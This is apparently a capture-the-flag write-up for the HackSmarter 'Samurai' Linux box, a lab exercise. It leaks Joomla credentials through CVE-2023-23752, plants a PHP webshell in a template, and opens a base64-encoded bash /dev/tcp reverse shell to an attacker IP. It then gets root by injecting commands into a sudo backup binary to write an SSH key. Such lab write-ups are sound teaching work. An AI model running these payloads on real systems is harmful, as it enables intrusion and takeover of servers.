---
title: "HSM: Samurai"
description: "HackSmarter Samurai (Linux, Easy): a step-by-step walkthrough from recon and web enumeration all the way to a root shell."
---

# HSM: Samurai

## Box info

- **Platform:** HackSmarter
- **OS:** Linux
- **Difficulty:** Easy
- **Release date:** 2026-03

??? danger "Attack chain (spoiler)"
    - Joomla **CVE-2023-23752** config leak
    - Admin panel login
    - PHP webshell **RCE**
    - Sudo **command injection** in `DbMaria`
    - **root**

## Recon

### OS guess

- TTL=62 could match a **Linux host** (default TTL 64) 2 hops away.

```console
$ ping -c1 10.1.155.65
[...]
64 bytes from 10.1.155.65: icmp_seq=1 ttl=62 time=118 ms
```

### Nmap

- Open TCP Ports

```console
$ sudo nmap -p- --min-rate 10000 10.1.155.65 --reason
[...]
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack ttl 62
80/tcp open  http    syn-ack ttl 62
```

- No Open UDP Ports

```console
$ sudo nmap -p- -sU --min-rate 10000 10.1.155.65
[...]
Not shown: 65501 open|filtered udp ports (no-response), 34 closed udp ports (port-unreach)
```

- Service Version and Nmap Common Scripts

```console
$ sudo nmap -p22,80 -sVC 10.1.155.65 --reason
[...]

22/tcp open  ssh     syn-ack ttl 62
OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)

80/tcp open  http    syn-ack ttl 62
Apache httpd 2.4.52 ((Ubuntu))
|_http-server-header: Apache/2.4.52 (Ubuntu)
|_http-title: Samurai
```

## Enumeration

### SSH (22)

- From Nmap output:

```text
22/tcp open  ssh     syn-ack ttl 62
OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
```

#### Package Footprinting

1. **Search**: `OpenSSH "8.9p1" "3ubuntu0.13"`
2. **Source**: [Launchpad - openssh 1:8.9p1-3ubuntu0.13](https://launchpad.net/ubuntu/+source/openssh/1:8.9p1-3ubuntu0.13)
3. **Result**:

    - openssh (1:8.9p1-3ubuntu0.13) jammy-security; urgency=medium
    - Release Date: 2025-04
    - Uploaded to: Jammy

#### OS Footprinting

1. **Search**: `ubuntu codenames`
2. **Source**: [Ubuntu - List of releases](https://ubuntu.com/project/docs/release-team/list-of-releases/)
3. **Result**:

    - Codename: Jammy Jellyfish
    - Version: Ubuntu 22.04 LTS
    - Release Date: 2022-04

#### Authentication method

- **Password-based authentication** is configured

- Manual check:

    ```console
    $ ssh root@10.1.155.65
    root@10.1.155.65's password: 
    ```

- Nmap Script

    ```console
    $ locate .nse | grep 'ssh.*auth'
    /usr/share/nmap/scripts/ssh-auth-methods.nse
    
    $ nmap -p22 --script ssh-auth-methods 10.1.155.65
    [...]
    PORT   STATE SERVICE
    22/tcp open  ssh
    | ssh-auth-methods: 
    |   Supported authentication methods: 
    |     publickey
    |_    password
    ```

#### Looking for CVEs

- Reference: https://www.cvedetails.com

- [List of CVEs sorted by CVSS score](https://www.cvedetails.com/vulnerability-list/vendor_id-97/product_id-585/version_id-1295259/Openbsd-Openssh-8.9.html?page=1&order=3)

- CVE-2024-6387 could be interesting but it's **not affected**

![CVE-2024-6387 details](CVE-2024-6387.png)

1. **Search**: `ubuntu fix CVE-2024-6387`
2. **Source**: [Ubuntu - Security CVE-2024-6387](https://ubuntu.com/security/CVE-2024-6387)
3. **Result**:

    - Ubuntu Release: 22.04 LTS jammy 
    - Fixed in 1:8.9p1-3ubuntu0.10 
    - 8.9p1-3ubuntu0.13 > 8.9p1-3ubuntu0.10
        - Conclusion: it's **fixed**

### HTTP (80)

- From Nmap output:

```text
80/tcp open  http    syn-ack ttl 62
Apache httpd 2.4.52 ((Ubuntu))
|_http-server-header: Apache/2.4.52 (Ubuntu)
|_http-title: Samurai
```

#### Site

- Static landing page with no links, just a background image and some text (possibly a hint)
- So far only **Apache** and **Ubuntu** are identified

    ```console
    $ curl -I http://10.1.155.65/
    HTTP/1.1 200 OK
    Date: Tue, 22 Dec 2026 00:06:33 GMT
    Server: Apache/2.4.52 (Ubuntu)
    Content-Type: text/html; charset=UTF-8
    ```

- This is what the site looks like

![website screenshot](site-landing-page.png)

#### Page Source

- References to images under `/assets/`:

```html
<img src="/assets/fix.png" class="bg" alt="Background Image">
[...]
<img src="/assets/logo.PNG" alt="Samurai Logo">
```

- `/assets/` → **403 Forbidden**. Directory listing is disabled.
- The error page footer discloses the **server banner**, confirming the Apache version:

```text
Apache/2.4.52 (Ubuntu) Server at 10.1.155.65 Port 80
```
#### robots.txt

- `/robots.txt` returns the **home page** (HTTP 200) instead of a text file
- no real `robots.txt` exists.

The server replies with the index page for paths that don't exist (**soft 404**). Confirmed with a random path:

```console
$ curl -I http://10.1.155.65/testingSoft404
HTTP/1.1 200 OK
```

> **Impact:** every non-existent path returns 200, so directory brute-forcing must filter the home page response (by size or word count) to avoid false positives.

#### Directory Brute Force

```console
$ dirsearch -u http://10.1.155.65 -o dirEnum.txt
[...]

$ cat dirEnum.txt | sort
[...]
```

!!! note "Annotated output"
    Sorted, trimmed and commented by me for readability. Not raw tool output.

```text
# 200 - Accessible. Directory/file structure of the site
# Grouped by size - same size likely means same content
	  0B http://10.1.155.65/configuration.php
	  0B http://10.1.155.65/templates/system/
	 31B http://10.1.155.65/administrator/cache/
	 31B http://10.1.155.65/administrator/logs/
	 31B http://10.1.155.65/cache/
	 31B http://10.1.155.65/cli/
	 31B http://10.1.155.65/components/
	 31B http://10.1.155.65/images/
	 31B http://10.1.155.65/includes/
	 31B http://10.1.155.65/layouts/
	 31B http://10.1.155.65/media/
	 31B http://10.1.155.65/modules/
	 31B http://10.1.155.65/plugins/
	 31B http://10.1.155.65/templates/
	 31B http://10.1.155.65/templates/index.html
	 31B http://10.1.155.65/tmp/
	 3KB http://10.1.155.65/web.config.txt
	 5KB http://10.1.155.65/README.txt
	 7KB http://10.1.155.65/htaccess.txt
	12KB http://10.1.155.65/administrator/
	12KB http://10.1.155.65/administrator/index.php
	18KB http://10.1.155.65/LICENSE.txt

# 301 - Adds a trailing slash to directories
	308B http://10.1.155.65/api  ->  http://10.1.155.65/api/
	[...]

# 403 - Exist but access denied
	276B http://10.1.155.65/administrator/.htaccess
	276B http://10.1.155.65/administrator/includes/
	276B http://10.1.155.65/assets/
	276B http://10.1.155.65/libraries
	276B http://10.1.155.65/libraries/
	276B http://10.1.155.65/libraries/phpmailer/
	276B http://10.1.155.65/libraries/tiny_mce
	276B http://10.1.155.65/libraries/tiny_mce/
	276B http://10.1.155.65/libraries/tinymce
	276B http://10.1.155.65/libraries/tinymce/
	276B http://10.1.155.65/.php
	276B http://10.1.155.65/server-status
	276B http://10.1.155.65/server-status/

# 404 - /api exists but all /api/* from wordlist return "Not Found"
```

#### Joomla CMS

- **Joomla Administrator Login** found by Directory Brute Force
- http://10.1.155.65/administrator/index.php

![joomla admin login](joomla-admin-login.png)

> Joomla! is a free and open-source content management system (CMS) for publishing web content. https://www.joomla.org/about-joomla.html

#### Joomla Pentesting Reference

1. **Search**: `hacktricks joomla`
2. **Source**: [Joomla - Pentesting Web Methodology (hacktricks)](https://hacktricks.wiki/en/network-services-pentesting/pentesting-web/joomla.html)

#### Joomla 4.2

- Reference: [Joomla Footprinting (hacktricks)](https://hacktricks.wiki/en/network-services-pentesting/pentesting-web/joomla.html#discoveryfootprinting)

- README.txt

    - http://10.1.155.65/README.txt	

	```text
	1- Overview
        * This is a Joomla! 4.x installation/upgrade package.
        * Joomla! Official site: https://www.joomla.org
        * Joomla! 4.2 version history [...]
	```

### CVE-2023-23752

- Reference: [API Unauthenticated Information Disclosure (hacktricks)](https://hacktricks.wiki/en/network-services-pentesting/pentesting-web/joomla.html#api-unauthenticated-information-disclosure)

> Joomla 4.0.0 through 4.2.7 is affected by **CVE-2023-23752**, an improper API access check that can disclose **configuration data**. Exposure depends on the deployed configuration and accessible API routes; upgrade rather than relying on route filtering.

> - Users: http://\<host\>/api/v1/users?public=true<br>
> - Config File: http://\<host\>/api/index.php/v1/config/application?public=true

- Users

```console
$ curl -s 'http://10.1.155.65/api/v1/users?public=true' | jq

[...]
  "type": "users",
  "id": "769",
  "attributes": {
    "id": 769,
    "name": "Oda",
    "username": "Miyamoto",
    "email": "oda@local.local",
    "block": 0,
    "sendEmail": 1,
    "registerDate": "2026-03-06 09:02:33",
    "lastvisitDate": "2026-12-20 04:59:09",
    "lastResetTime": null,
    "resetCount": 0,
    "group_count": 1,
    "group_names": "Super Users"
  }
[...]
```

```console
$ curl -s 'http://10.1.155.65/api/index.php/v1/config/application?public=true' | jq

[...]
{
  "type": "application",
  "id": "224",
  "attributes": {
    "user": "joomla425",
    "id": 224
  }
},
{
  "type": "application",
  "id": "224",
  "attributes": {
    "password": "Pa847word987@Joomla456",
    "id": 224
  }
},
{
  "type": "application",
  "id": "224",
  "attributes": {
    "db": "Dbjoomla",
    "id": 224
  }
},
[...]
```

#### Joomla Creds

```text
Miyamoto:Pa847word987@Joomla456
```

## Exploit

### Joomla Administrator Panel

![Joomla Administrator Panel](joomla-admin-panel.png)

### RCE

- Reference: [Joomla - RCE (hacktricks)](https://hacktricks.wiki/en/network-services-pentesting/pentesting-web/joomla.html#rce)

![Hacktricks - Joomla RCE screenshot](hacktricks-joomla-rce.png)

### Minimal PHP webshell

- System > Templates > System Templates

![Joomla System Templates](joomla-system-templates.png)

- Objectives, if possible:

	- Use an existing document
	- Keep the default behavior working

- Adding the webshell:

```php
system($_GET['cmd']);
```

![Joomla - edit source](joomla-template-source.png)

- It works:

```console
$ curl 'http://10.1.155.65/templates/cassiopeia/error.php?cmd=id'
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

### Revshell from Webshell

- Add whitespace to the payload until the base64 output is clean (no `+`, `/` or `=`, which would break the URL)

```console
$ echo 'bash -i >& /dev/tcp/10.200.146.252/1337 0>&1' | base64
YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4yMDAuMTQ2LjI1Mi8xMzM3IDA+JjEK

$ echo 'bash  -i >& /dev/tcp/10.200.146.252/1337 0>&1' | base64
YmFzaCAgLWkgPiYgL2Rldi90Y3AvMTAuMjAwLjE0Ni4yNTIvMTMzNyAwPiYxCg==

$ echo 'bash  -i >& /dev/tcp/10.200.146.252/1337 0>&1  ' | base64
YmFzaCAgLWkgPiYgL2Rldi90Y3AvMTAuMjAwLjE0Ni4yNTIvMTMzNyAwPiYxICAK
```

!!! note "About curl command"
    The easiest way to get the reverse shell is usually the browser's address bar.

    We'll use curl instead, but there are a couple of considerations:

    - `--data-urlencode <data>`: the data needs to be URL-encoded
    - `-G`: forces the parameters into the query string as a GET request. The webshell only reads `cmd` from GET, and without `-G` the encoded data would go in a POST body

- Request the reverse shell

```bash
curl -G 'http://10.1.155.65/templates/cassiopeia/error.php' \
--data-urlencode 'cmd=echo YmFzaCAgLWkgPiYgL2Rldi90Y3AvMTAuMjAwLjE0Ni4yNTIvMTMzNyAwPiYxICAK | base64 -d | bash'
```

- Reverse shell established as **www-data**

```console
$ nc -nvlp 1337
listening on [any] 1337 ...
connect to [10.200.146.252] from (UNKNOWN) [10.1.155.65] 60424
bash: cannot set terminal process group (777): Inappropriate ioctl for device
bash: no job control in this shell
www-data@streetcoder:/var/www/html/templates/cassiopeia$
```

## Post-Exploitation

### Groups

```console
www-data@streetcoder:/var/www/html/templates/cassiopeia$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

### Users with a Shell

```console
$ cat /etc/passwd | grep 'sh$'
root:x:0:0:root:/root:/bin/bash
```

### /var/www as Home

```console
$ cat /etc/passwd | grep 'www-data'
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
```
### User flag

```console
www-data@streetcoder:/var/www$ ls -1
html
html.bak_2026-03-06_084923
user.txt

www-data@streetcoder:/var/www$ file user.txt 
user.txt: Unicode text, UTF-8 text

www-data@streetcoder:/var/www$ wc -c user.txt 
23 user.txt

www-data@streetcoder:/var/www$ cat user.txt
[...REDACTED...]
```

### SUDO Permissions

- `/opt/backup/DbMaria` can be run **as root with no password**
```console
www-data@streetcoder:/var/www$ sudo -l
Matching Defaults entries for www-data on streetcoder:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User www-data may run the following commands on streetcoder:
    (root) NOPASSWD: /opt/backup/DbMaria
```

### Inspecting DbMaria

```console
$ file /opt/backup/DbMaria
/opt/backup/DbMaria: setuid ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=dfb0bf8319563ccca311f917b82f9ca0a051204f, for GNU/Linux 3.2.0, not stripped

$ strings /opt/backup/DbMaria
[...]
system
setuid
snprintf
[...]
Usage: %s <database>
mariadb-dump --socket=/run/mysqld/mysqld.sock -u root %s > /tmp/backup.sql
```

### Directories involved

```console
$ ls -ld /opt/backup/
drwxr-xr-x 2 root root 4096 Mar  6  2026 /opt/backup/

$ which mariadb-dump
/usr/bin/mariadb-dump

$ ls -l /usr/bin/mariadb-dump
-rwxr-xr-x 1 root root 4129728 Oct 11  2025 /usr/bin/mariadb-dump

$ ls -l /tmp/backup.sql
ls: cannot access '/tmp/backup.sql': No such file or directory
```

### Checking Binary behavior

```console
$ sudo /opt/backup/DbMaria 
Usage: /opt/backup/DbMaria <database>

$ sudo /opt/backup/DbMaria testing
mariadb-dump: Got error: 1049: "Unknown database 'testing'" when selecting the database
 
$ sudo /opt/backup/DbMaria Dbjoomla
 
$ file /tmp/backup.sql
/tmp/backup.sql: ASCII text, with very long lines (24122)

$ head /tmp/backup.sql
/*M!999999\- enable the sandbox mode */ 
-- MariaDB dump 10.19  Distrib 10.6.23-MariaDB, for debian-linux-gnu (x86_64)
--
-- Host: localhost    Database: Dbjoomla
-- ------------------------------------------------------
-- Server version       10.6.23-MariaDB-0ubuntu0.22.04.1

/*!40101 SET @OLD_CHARACTER_SET_CLIENT=@@CHARACTER_SET_CLIENT */;
/*!40101 SET @OLD_CHARACTER_SET_RESULTS=@@CHARACTER_SET_RESULTS */;
/*!40101 SET @OLD_COLLATION_CONNECTION=@@COLLATION_CONNECTION */;
```

### Command Injection

- References:
- https://github.com/swisskyrepo/PayloadsAllTheThings/
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection#basic-commands

![PayloadsAllTheThings - Command Injection - Chaining Commands](payloadsallthethings-screenshot.png)

!!! note "Why `command1`"
    The binary builds `mariadb-dump ... -u root <arg> > /tmp/backup.sql`, where `<arg>` is the database name we pass. Following the PayloadsAllTheThings `command1; command2` pattern, `command1` is just a dummy database name: the `;` breaks out to chain our own command, and the trailing `#` comments out the rest of the original line (the `> /tmp/backup.sql` redirection).

```console
$ sudo /opt/backup/DbMaria 'command1; touch /tmp/testing #'
[...]

$ ls -l /tmp/testing 
-rw-r--r-- 1 root root 0 Dec 23 21:20 /tmp/testing
```

### Root Shell

- We create an SSH key on the attacker machine

```console
$ ssh-keygen
Generating public/private ed25519 key pair.
Enter file in which to save the key [...]: myKey

$ ls -1
myKey
myKey.pub
```

- Adding myKey.pub to /root/.ssh/authorized_keys

```console
$ sudo /opt/backup/DbMaria 'command1; mkdir /root/.ssh; chmod 700 /root/.ssh; touch /root/.ssh/authorized_keys; chmod 600 /root/.ssh/authorized_keys #'
[...]

$ sudo /opt/backup/DbMaria 'command1; echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFQUj6CWQwOni5zkSZ8TawuhwSYNDijT8SGMhZLNfd48" > /root/.ssh/authorized_keys #'
[...]
```

- Shell as root (SSH)

```console
$ ssh -i myKey root@10.1.155.65
Welcome to Ubuntu 22.04.5 LTS (GNU/Linux 5.15.0-171-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

 System information as of Wed Dec 23 09:34:24 PM UTC 2026

  System load:  0.08               Processes:             118
  Usage of /:   53.0% of 11.21GB   Users logged in:       0
  Memory usage: 17%                IPv4 address for eth0: 10.1.155.65
  Swap usage:   0%


Expanded Security Maintenance for Applications is not enabled.

66 updates can be applied immediately.
To see these additional updates run: apt list --upgradable

Enable ESM Apps to receive additional future security updates.
See https://ubuntu.com/esm or run: sudo pro status


The list of available updates is more than a week old.
To check for new updates run: sudo apt update

Last login: Sun Dec 20 22:47:42 2026 from 10.0.0.247

root@streetcoder:~# cat root.txt 
[...REDACTED...]
```